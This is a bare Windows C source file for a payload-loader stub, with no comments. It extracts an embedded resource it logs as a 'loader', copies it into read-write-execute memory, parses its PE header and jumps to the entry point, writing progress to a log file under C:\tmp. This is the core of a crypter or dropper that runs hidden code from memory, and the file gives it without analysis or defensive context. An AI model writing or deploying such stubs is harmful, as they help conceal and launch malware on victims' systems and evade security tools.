#include <windows.h>
#include <stdarg.h>
#include <stdint.h>
#define RES_ID 1
static HANDLE g_f;
void logmsg(const char*f,...){char b[400];va_list a;va_start(a,f);int n=wvsprintfA(b,f,a);va_end(a);
 if(n>0){b[n]=13;b[n+1]=10;DWORD w;if(g_f)WriteFile(g_f,b,n+2,&w,0);}}

int main(void)
{
    g_f = CreateFileA("C:\\tmp\\pavokwi\\log.txt", GENERIC_WRITE, FILE_SHARE_READ,
                       0, CREATE_ALWAYS, 0, 0);
    logmsg("stub up");

    HRSRC r=FindResourceA(0,MAKEINTRESOURCEA(RES_ID),"RCDATA");
    if(!r){ logmsg("res missing %lu",GetLastError()); return 1; }
    HGLOBAL g=LoadResource(0,r);
    DWORD n=SizeofResource(0,r);
    unsigned char *p=(unsigned char*)LockResource(g);
    if(!p||!n){ logmsg("lock fail"); return 2; }
    logmsg("loader %lu bytes", n);

    unsigned char *map=(unsigned char*)VirtualAlloc(0,n,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE);
    if(!map){ logmsg("alloc err %lu", GetLastError()); return 3; }
    memcpy(map,p,n);
    FlushInstructionCache(GetCurrentProcess(),map,n);
    logmsg("copied %p", map);

    uint32_t pe=*(uint32_t*)(map+0x3C);
    logmsg("pe %lu", pe);
    unsigned char *opt=map+pe+24;
    if(*(unsigned short*)opt!=0x20b){ logmsg("bad magic %x",*(unsigned short*)opt); return 5; }
    uint32_t entry=*(uint32_t*)(opt+16);
    logmsg("entry %lu -> %p", entry, map+entry);

    int(*fn)(void*,unsigned long)=(int(*)(void*,unsigned long))(map+entry);
    logmsg("calling");
    int rc=fn(map,(unsigned long)n);
    logmsg("rc %d", rc);
    Sleep(2000);
    if(g_f) CloseHandle(g_f);
    return rc;
}
